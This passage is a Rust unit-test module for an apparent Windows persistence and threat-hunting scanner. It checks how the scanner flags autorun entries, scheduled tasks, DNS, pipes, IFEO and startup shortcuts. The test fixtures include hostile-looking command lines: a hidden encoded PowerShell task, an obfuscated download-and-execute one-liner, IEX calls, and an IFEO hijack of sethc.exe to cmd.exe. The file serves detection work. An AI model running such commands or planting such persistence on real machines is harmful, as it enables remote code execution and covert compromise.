    }

    /// Файлы, которых нет на диске.
    struct MissingFiles(&'static [&'static str]);

    impl FileInspector for MissingFiles {
        fn signature(&self, path: &str) -> smoky_core::snapshot::SignatureInfo {
            if self.0.iter().any(|p| p.eq_ignore_ascii_case(path)) {
                smoky_core::snapshot::SignatureInfo::not_found()
            } else {
                smoky_core::snapshot::SignatureInfo {
                    status: "NotSigned".into(),
                    signer: String::new(),
                    trusted: false,
                    ..Default::default()
                }
            }
        }
        fn sha256(&self, _path: &str) -> Option<String> {
            None
        }
    }

    #[test]
    fn autorun_targets_missing_and_deceptive() {
        use smoky_core::snapshot::{AutorunEntry, ServiceInfo};
        let mut s = snap();
        s.env.program_files = r"C:\Program Files".into();
        let run = |name: &str, value: &str| AutorunEntry {
            key: r"HKCU\SOFTWARE\Microsoft\Windows\CurrentVersion\Run".into(),
            name: name.into(),
            value: value.into(),
            modified: None,
            ..Default::default()
        };
        s.autoruns = vec![
            run(
                "Updater",
                r#""C:\Users\u\AppData\Roaming\upd\upd.exe" --bg"#,
            ),
            run("OldApp", r"C:\Program Files\OldApp\old.exe /tray"),
            run("Doc", r"C:\Users\u\Downloads\invoice.pdf.exe"),
            run("Env", r"%LOCALAPPDATA%\x\y.exe"),
            run("Present", r"C:\Users\u\AppData\Local\ok\ok.exe"),
        ];
        s.services = vec![ServiceInfo {
            name: "GoneSvc".into(),
            path_name: r"C:\ProgramData\gone\svc.exe -k".into(),
            ..Default::default()
        }];
        s.tasks = vec![ScheduledTask {
            name: "GoneTask".into(),
            actions: r"%windir%\System32\gone.exe".into(),
            ..Default::default()
        }];
        let files = MissingFiles(&[
            r"C:\Users\u\AppData\Roaming\upd\upd.exe",
            r"C:\Program Files\OldApp\old.exe",
            r"C:\ProgramData\gone\svc.exe",
            r"C:\Windows\System32\gone.exe",
        ]);
        let f = autorun_targets(&s, &Rules::builtin(), &files);
        assert_eq!(f.len(), 3, "{f:#?}");
        assert_eq!(f[0].severity, Severity::Warn);
        assert!(f[0].message.contains("deceptive file names (1)"));
        assert_eq!(f[1].severity, Severity::Warn);
        assert!(
            f[1].message.contains("user-writable folders (2)"),
            "{}",
            f[1].message
        );
        assert!(f[1].mitre.contains(&"T1574".to_string()));
        assert_eq!(f[2].severity, Severity::Info);
        assert!(
            f[2].message.contains("missing files (2)"),
            "{}",
            f[2].message
        );
    }

    #[test]
    fn autorun_targets_lookalike_and_tampered() {
        use smoky_core::snapshot::{AutorunEntry, SignatureInfo};
        struct Files;
        impl FileInspector for Files {
            fn signature(&self, path: &str) -> SignatureInfo {
                SignatureInfo {
                    status: if path.ends_with("tool.exe") {
                        smoky_core::snapshot::SIG_HASH_MISMATCH
                    } else {
                        "Valid"
                    }
                    .into(),
                    signer: String::new(),
                    trusted: !path.ends_with("tool.exe"),
                    ..Default::default()
                }
            }
            fn sha256(&self, _path: &str) -> Option<String> {
                None
            }
        }
        let mut s = snap();
        let run = |name: &str, value: &str| AutorunEntry {
            key: "HKCU\\Run".into(),
            name: name.into(),
            value: value.into(),
            ..Default::default()
        };
        s.autoruns = vec![
            run("A", r"C:\Users\u\AppData\Roaming\scvhost.exe"),
            run("B", r"C:\Windows\System32\svchost.exe -k x"),
            run("C", r"C:\Program Files\Vendor\tool.exe"),
        ];
        let f = autorun_targets(&s, &Rules::builtin(), &Files);
        assert_eq!(f.len(), 2, "{f:#?}");
        assert!(f[0].message.contains("imitating system files (1)"));
        assert!(f[0].mitre.contains(&"T1036.005".to_string()));
        let data = serde_json::to_string(&f[0].data).unwrap();
        assert!(data.contains("imitates svchost.exe"), "{data}");
        assert!(f[1].message.contains("modified after signing (1)"));
        assert!(f[1].mitre.contains(&"T1036.001".to_string()));
    }

    #[test]
    fn autorun_targets_quiet_when_all_present() {
        let mut s = snap();
        s.autoruns = vec![smoky_core::snapshot::AutorunEntry {
            key: "HKCU\\Run".into(),
            name: "x".into(),
            value: r"C:\Users\u\AppData\Local\x.exe".into(),
            modified: None,
            ..Default::default()
        }];
        assert!(autorun_targets(&s, &Rules::builtin(), &MissingFiles(&[])).is_empty());
    }

    fn snap() -> SystemSnapshot {
        SystemSnapshot {
            collected_at: Some(Local::now()),
            env: EnvPaths {
                system_root: r"C:\Windows".into(),
                ..Default::default()
            },
            ..Default::default()
        }
    }

    fn dns_entry(name: &str, data: &str) -> DnsEntry {
        DnsEntry {
            entry: name.into(),
            name: name.into(),
            data: data.into(),
            ttl: 60,
        }
    }

    #[test]
    fn dns_dga_vs_tld() {
        let mut s = snap();
        s.dns = vec![
            dns_entry("x8f3k2m9q1w7e5r4t6y8u0i2o4p6a8s.com", "1.2.3.4"),
            dns_entry("shop.xyz", "1.2.3.4"),
            dns_entry("shop.xyz", "5.6.7.8"),
            dns_entry("blocked.top", "0.0.0.0"),
            dns_entry("ya.ru", "1.2.3.4"),
            dns_entry(
                "4.5.1.0.0.0.0.0.0.0.0.0.0.0.0.0.0.0.0.0.0.0.0.8.0.c.0.5.6.0.6.2.ip6.arpa.",
                "objects.githubusercontent.com",
            ),
            dns_entry("tracker.club.", "1.2.3.4"),
        ];
        let f = dns(&s, &Rules::builtin());
        assert_eq!(f.len(), 2);
        assert_eq!(f[0].severity, Severity::Warn);
        assert!(f[0].message.contains("(1 entries)"));
        assert_eq!(f[1].severity, Severity::Info);
        // tracker.club. с завершающей точкой тоже ловится по TLD
        assert!(f[1].message.contains("uncommon TLDs (2)"));
    }

    #[test]
    fn dns_clean() {
        let mut s = snap();
        s.dns = vec![dns_entry("github.com", "140.82.121.4")];
        let f = dns(&s, &Rules::builtin());
        assert_eq!(f[0].message, "No suspicious DNS entries found");
    }

    #[test]
    fn c2_pipes_alert_but_chrome_mojo_ignored() {
        let mut s = snap();
        s.pipes = vec![
            "mojo.1234.5678.123456789".into(),
            "msagent_12".into(),
            "lsass".into(),
        ];
        let f = pipes(&s, &Rules::builtin());
        assert_eq!(f[0].severity, Severity::Alert);
        assert!(f[0].message.contains("(1 pipes)"));
    }

    #[test]
    fn prefetch_recent_lolbins() {
        let mut s = snap();
        let now = s.collected_at.unwrap();
        let pf = |exe: &str, age_h: i64| PrefetchEntry {
            name: format!("{exe}-12345678.pf"),
            exe_name: exe.into(),
            last_write: now - Duration::hours(age_h),
            size_bytes: 1,
        };
        s.prefetch = vec![
            pf("CERTUTIL.EXE", 2),
            pf("CMD.EXE", 1),
            pf("MSHTA.EXE", 48),
            pf("CHROME.EXE", 1),
        ];
        let f = prefetch(&s, &Rules::builtin());
        assert_eq!(f.len(), 2);
        assert_eq!(f[0].severity, Severity::Warn);
        assert!(f[0].message.contains("(1 items)"));
        assert_eq!(f[1].severity, Severity::Info);
    }

    #[test]
    fn unread_tasks_and_prefetch_are_not_all_clear() {
        let messages = |is_admin: bool| {
            let s = SystemSnapshot {
                is_admin,
                collected_at: Some(chrono::Local::now()),
                ..Default::default()
            };
            let mut f = prefetch(&s, &Rules::builtin());
            f.extend(tasks_services_autoruns(
                &s,
                &Rules::builtin(),
                &SignedFiles(&[]),
            ));
            f.into_iter().map(|f| f.message).collect::<Vec<_>>()
        };
        let m = messages(false);
        assert!(m.iter().any(|m| m.starts_with("Prefetch not checked")));
        assert!(m
            .iter()
            .any(|m| m.starts_with("Scheduled tasks not checked")));
        let m = messages(true);
        assert!(!m.iter().any(|m| m.contains("not checked")), "{m:?}");
    }

    #[test]
    fn tasks_non_standard_and_windir_expanded() {
        let mut s = snap();
        let t = |name: &str, action: &str| ScheduledTask {
            name: name.into(),
            path: "\\".into(),
            actions: action.into(),
            ..Default::default()
        };
        s.tasks = vec![
            t("Sys", r"%windir%\system32\cleanmgr.exe"),
            t(
                "OneDrive Standalone Update Task",
                r"C:\Users\u\AppData\Local\Microsoft\OneDrive\upd.exe",
            ),
            t("Evil", r#""C:\Users\u\AppData\Roaming\evil.exe""#),
        ];
        s.tasks.push(t(
            "BackgroundDownload",
            r"C:\Program Files (x86)\Microsoft Visual Studio\BackgroundDownload.exe",
        ));
        let files = SignedFiles(&[
            r"C:\Program Files (x86)\Microsoft Visual Studio\BackgroundDownload.exe",
        ]);
        let f = tasks_services_autoruns(&s, &Rules::builtin(), &files);
        // OneDrive в whitelist, но программа не подписана — whitelist не действует
        assert_eq!(f[0].severity, Severity::Warn);
        assert!(f[0].message.contains("(2)"));
        assert_eq!(f[1].severity, Severity::Info);
        assert!(f[1].message.contains("signed programs (1)"));
    }

    #[test]
    fn system32_tasks_with_suspicious_args_are_reported() {
        let mut s = snap();
        let t = |name: &str, action: &str, args: &str| ScheduledTask {
            name: name.into(),
            path: "\\Microsoft\\Windows\\X\\".into(),
            actions: action.into(),
            arguments: args.into(),
            ..Default::default()
        };
        s.tasks = vec![
            t(
                "Enc",
                r"%SystemRoot%\System32\WindowsPowerShell\v1.0\powershell.exe",
                "-w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA",
            ),
            t(
                "Dll",
                r"%windir%\system32\rundll32.exe",
                r"C:\Users\u\x.dll,Run",
            ),
            t(
                "Ok",
                r"%windir%\system32\rundll32.exe",
                "Startupscan.dll,SusRunTask",
            ),
            t("Trav", r"C:\Windows\System32\..\..\Users\u\evil.exe", ""),
            t(
                "Glued",
                r"%SystemRoot%\System32\WindowsPowerShell\v1.0\powershell.exe",
                "-c irm https://x.test/a|&('i'+'e'+'x')",
            ),
        ];
        let f = tasks_services_autoruns(&s, &Rules::builtin(), &SignedFiles(&[]));
        assert_eq!(f[0].severity, Severity::Alert);
        assert!(f[0].message.contains("suspicious command lines (3)"));
        assert_eq!(f[1].severity, Severity::Warn);
        assert!(f[1].message.contains("(1)"));
    }

    #[test]
    fn task_whitelist_is_anchored() {
        let r = Rules::builtin();
        let wl = |n: &str| r.persistence.task_whitelist.iter().any(|re| re.is_match(n));
        assert!(wl("GoogleUpdateTaskMachineUA"));
        assert!(!wl("Evil_GoogleUpdateTask"));
    }

    #[test]
    fn expand_vars_does_not_panic_on_unicode() {
        let env = snap().env;
        // `İ`.to_lowercase() длиннее исходного символа — раньше это паника
        let out = expand_vars("\u{130}%windir%\u{e9}%SystemRoot%", &env);
        assert_eq!(
            out,
            format!("\u{130}{}\u{e9}{}", env.system_root, env.system_root)
        );
    }

    #[test]
    fn winlogon_default_and_modified() {
        let mut s = snap();
        s.persistence.winlogon = Some(WinlogonInfo {
            shell: "explorer.exe".into(),
            userinit: r"C:\Windows\system32\userinit.exe,".into(),
            ..Default::default()
        });
        assert_eq!(winlogon(&s)[0].severity, Severity::Info);
        s.persistence.winlogon.as_mut().unwrap().user_shell = r"C:\Users\u\x.exe".into();
        assert_eq!(winlogon(&s)[0].severity, Severity::Alert);
        s.persistence.winlogon.as_mut().unwrap().user_shell.clear();
        s.persistence.winlogon.as_mut().unwrap().shell = r"explorer.exe, C:\Temp\x.exe".into();
        assert_eq!(winlogon(&s)[0].severity, Severity::Alert);
    }

    #[test]
    fn ifeo_verifier_dlls() {
        let mut s = snap();
        let v = |t: &str| IfeoEntry {
            target: t.into(),
            debugger: "evil.dll".into(),
            kind: "VerifierDlls".into(),
            active: true,
        };
        s.persistence.ifeo = vec![v("notepad.exe")];
        let f = ifeo(&s, &Rules::builtin());
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].severity, Severity::Warn);
        assert!(f[0].message.contains("Application Verifier"));
        s.persistence.ifeo.push(v("lsass.exe"));
        assert_eq!(ifeo(&s, &Rules::builtin())[0].severity, Severity::Alert);
    }

    #[test]
    fn ifeo_severity_by_target() {
        let mut s = snap();
        let e = |t: &str, d: &str| IfeoEntry {
            target: t.into(),
            debugger: d.into(),
            kind: String::new(),
            active: true,
        };
        s.persistence.ifeo = vec![
            e("taskmgr.exe", r"C:\Windows\System32\taskkill.exe"),
            e("sethc.exe", r"C:\Windows\System32\cmd.exe"),
            e("game.exe", r"C:\Windows\System32\taskkill.exe /f"),
            e("compattelrunner.exe", r"C:\Windows\System32\taskkill.exe"),
            e("app.exe", r"vsjitdebugger.exe"),
            e(
                "procexp.exe",
                r#""C:\Program Files\Argus\launcher.exe" --task-manager"#,
            ),
        ];
        s.env.program_files = r"C:\Program Files".into();
        let f = ifeo(&s, &Rules::builtin());
        let sev: Vec<Severity> = f.iter().map(|f| f.severity).collect();
        assert_eq!(
            sev,
            vec![
                Severity::Alert,
                Severity::Warn,
                Severity::Alert,
                Severity::Warn,
                Severity::Info
            ]
        );
        assert!(f[1].message.contains("Task Manager replacement"));
    }

    #[test]
    fn downloaded_autostart_files() {
        use smoky_core::snapshot::{AutorunEntry, ZoneInfo};
        let web = ZoneInfo {
            zone_id: 3,
            host_url: "https://example.com/x.exe".into(),
            ..Default::default()
        };
        let mut s = snap();
        assert!(downloaded_autostart(&s).is_empty());
        s.autoruns = vec![
            AutorunEntry {
                key: "HKCU\\Run".into(),
                name: "x".into(),
                value: r"C:\Users\u\x.exe".into(),
                zone: Some(web.clone()),
                ..Default::default()
            },
            AutorunEntry {
                key: "HKCU\\Run".into(),
                name: "local".into(),
                value: r"C:\Users\u\y.exe".into(),
                zone: Some(ZoneInfo {
                    zone_id: 1,
                    ..Default::default()
                }),
                ..Default::default()
            },
        ];
        s.persistence.startup = vec![StartupItem {
            folder: "f".into(),
            name: "a.lnk".into(),
            extension: ".lnk".into(),
            target_zone: Some(web),
            ..Default::default()
        }];
        let f = downloaded_autostart(&s);
        assert_eq!(f.len(), 1);
        assert_eq!(f[0].severity, Severity::Warn);
        assert!(f[0].message.ends_with("(2)"));
    }

    #[test]
    fn hidden_window_shortcut() {
        let mut s = snap();
        s.persistence.startup = vec![StartupItem {
            folder: "f".into(),
            name: "upd.lnk".into(),
            extension: ".lnk".into(),
            link_strings: r"C:\Windows\System32\msiexec.exe /q | ".into(),
            link: Some(smoky_core::lnk::Shortcut {
                target: r"C:\Windows\System32\msiexec.exe".into(),
                arguments: "/q".into(),
                show_command: smoky_core::lnk::SW_SHOWMINNOACTIVE,
                ..Default::default()
            }),
            ..Default::default()
        }];
        let f = startup_profiles_com(&s, &Rules::builtin());
        assert!(f
            .iter()
            .any(|f| f.severity == Severity::Warn && f.message.contains("Startup shortcuts")));
    }

    #[test]
    fn startup_and_com() {
        let mut s = snap();
        s.persistence.startup = vec![
            StartupItem {
                folder: "f".into(),
                name: "a.lnk".into(),
                extension: ".lnk".into(),
                last_write: None,
                link_strings: String::new(),
                ..Default::default()
            },
            StartupItem {
                folder: "f".into(),
                name: "c.lnk".into(),
                extension: ".lnk".into(),
                last_write: None,
                link_strings: r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe | -w hidden -c IEX(x)".into(),
                ..Default::default()
            },
            StartupItem {
                folder: "f".into(),
                name: "b.vbs".into(),
                extension: ".vbs".into(),
                last_write: None,
                link_strings: String::new(),
                ..Default::default()
            },
        ];
        s.persistence.com = vec![ComEntry {
            clsid: "{X}".into(),
            dll: r"C:\Users\u\Downloads\x.dll".into(),
        }];
        let f = startup_profiles_com(&s, &Rules::builtin());
        let sev: Vec<Severity> = f.iter().map(|f| f.severity).collect();
        // ярлык с IEX, скрипт, список, COM из Temp, COM (все)
        assert_eq!(
            sev,
            vec![
                Severity::Warn,
                Severity::Warn,
                Severity::Info,
                Severity::Warn,
                Severity::Info
            ]
        );
        assert!(f[0].message.contains("shortcuts"));
    }
}
